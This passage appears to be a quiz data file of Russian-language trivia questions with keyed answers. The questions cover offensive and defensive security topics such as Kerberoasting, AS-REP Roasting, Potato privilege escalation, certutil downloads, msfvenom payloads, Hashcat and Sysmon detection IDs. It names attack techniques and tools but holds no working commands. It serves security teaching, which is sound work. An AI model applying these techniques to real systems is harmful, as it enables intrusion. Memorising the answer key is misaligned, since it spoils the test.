    options: ['kernel.randomize_va_space = 2', 'kernel.aslr = enabled', 'vm.randomize_stack = 1', 'fs.suid_dumpable = 0'],
    correctIndex: 0,
    topicTags: ['aslr', 'linux-hardening', 'sysctl']
  },
  {
    id: 'triv_s2_5',
    minModule: 12,
    minSector: 2,
    question: 'Какая привилегия Windows User Rights позволяет сервисной учетной записи повышать права до SYSTEM через атаку Potato (PrintSpoofer, GodPotato)?',
    options: ['SeImpersonatePrivilege', 'SeShutdownPrivilege', 'SeBackupPrivilege', 'SeRemoteShutdownPrivilege'],
    correctIndex: 0,
    topicTags: ['windows-privesc', 'seimpersonate', 'godpotato']
  },
  {
    id: 'triv_s2_6',
    minModule: 12,
    minSector: 2,
    question: 'Какая атака на Active Directory запрашивает билеты TGS для учетных записей служб с назначенными SPN с целью оффлайн-взлома хэшей Kerberos?',
    options: ['Kerberoasting', 'AS-REP Roasting', 'DCSync', 'Golden Ticket'],
    correctIndex: 0,
    topicTags: ['kerberos', 'kerberoasting', 'active-directory']
  },
  {
    id: 'triv_s2_7',
    minModule: 12,
    minSector: 2,
    question: 'Какая атака на Active Directory нацелена на учетные записи с отключенной предварительной аутентификацией Kerberos (DONT_REQ_PREAUTH)?',
    options: ['AS-REP Roasting', 'Kerberoasting', 'Pass-the-Hash', 'Overpass-the-Hash'],
    correctIndex: 0,
    topicTags: ['kerberos', 'as-rep-roasting', 'active-directory']
  },
  {
    id: 'triv_s2_8',
    minModule: 12,
    minSector: 2,
    question: 'Какой инструмент с открытым исходным кодом использует графовую базу данных Neo4j для визуализации скрытых путей эскалации прав в Active Directory?',
    options: ['BloodHound', 'Mimikatz', 'PowerView', 'Impacket'],
    correctIndex: 0,
    topicTags: ['bloodhound', 'active-directory', 'graph-theory']
  },
  {
    id: 'triv_s2_9',
    minModule: 13,
    minSector: 2,
    question: 'В чем ключевое преимущество Reverse Shell перед Bind Shell при эксплуатации удаленного хоста?',
    options: [
      'Исходящие подключения на порты 80/443 обычно разрешены брандмауэрами и NAT, в отличие от входящих портов Bind Shell',
      'Reverse Shell работает без компилятора Python',
      'Bind Shell шифрует весь трафик ключом RSA 4096',
      'Reverse Shell не создает процессов в диспетчере задач'
    ],
    correctIndex: 0,
    topicTags: ['reverse-shell', 'bind-shell', 'firewalls']
  },
  {
    id: 'triv_s2_10',
    minModule: 13,
    minSector: 2,
    question: 'Какой легитимный бинарник Windows (LOLBin) позволяет скачать файл по HTTP одной командой без использования PowerShell?',
    options: ['certutil.exe', 'notepad.exe', 'explorer.exe', 'taskmgr.exe'],
    correctIndex: 0,
    topicTags: ['lolbins', 'certutil', 'file-transfers']
  },
  {
    id: 'triv_s2_11',
    minModule: 13,
    minSector: 2,
    question: 'В чем разница между staged и stageless пейлоадами в Metasploit (msfvenom)?',
    options: [
      'Staged отправляет компактный загрузчик, скачивающий остальной payload по частям, а Stageless содержит весь монолитный код',
      'Staged не работает через протокол TCP',
      'Stageless доступен только для 32-битных систем',
      'Staged пейлоады не детектируются EDR'
    ],
    correctIndex: 0,
    topicTags: ['msfvenom', 'metasploit', 'payloads']
  },
  {
    id: 'triv_s2_12',
    minModule: 14,
    minSector: 2,
    question: 'Какой номер режима (-m) используется в утилите Hashcat для перебора стандартных хэшей NTLM Windows?',
    options: ['1000', '0', '1800', '5600'],
    correctIndex: 0,
    topicTags: ['hashcat', 'ntlm', 'hash-modes']
  },
  {
    id: 'triv_s2_13',
    minModule: 14,
    minSector: 2,
    question: 'Какой инструмент из пакета John the Ripper извлекает хэш закрытого SSH-ключа (id_rsa) для последующего подбора пароля?',
    options: ['ssh2john', 'zip2john', 'unshadow', 'rar2john'],
    correctIndex: 0,
    topicTags: ['john-the-ripper', 'ssh2john', 'hash-extraction']
  },
  {
    id: 'triv_s2_14',
    minModule: 15,
    minSector: 2,
    question: 'Какой Event ID в журнале безопасности Windows Security Log фиксирует успешный сетевой вход (Logon Type 3), характерный для атаки Pass-the-Hash?',
    options: ['Event ID 4624', 'Event ID 4625', 'Event ID 1102', 'Event ID 7045'],
    correctIndex: 0,
    topicTags: ['windows-event-logs', 'pass-the-hash', 'event-4624']
  },
  {
    id: 'triv_s2_15',
    minModule: 15,
    minSector: 2,
    question: 'Какой Event ID в журнале Sysmon регистрирует факт обращения процесса к памяти LSASS (ProcessAccess)?',
    options: ['Event ID 10', 'Event ID 1', 'Event ID 3', 'Event ID 7'],
    correctIndex: 0,
    topicTags: ['sysmon', 'lsass', 'process-access']
  }
];

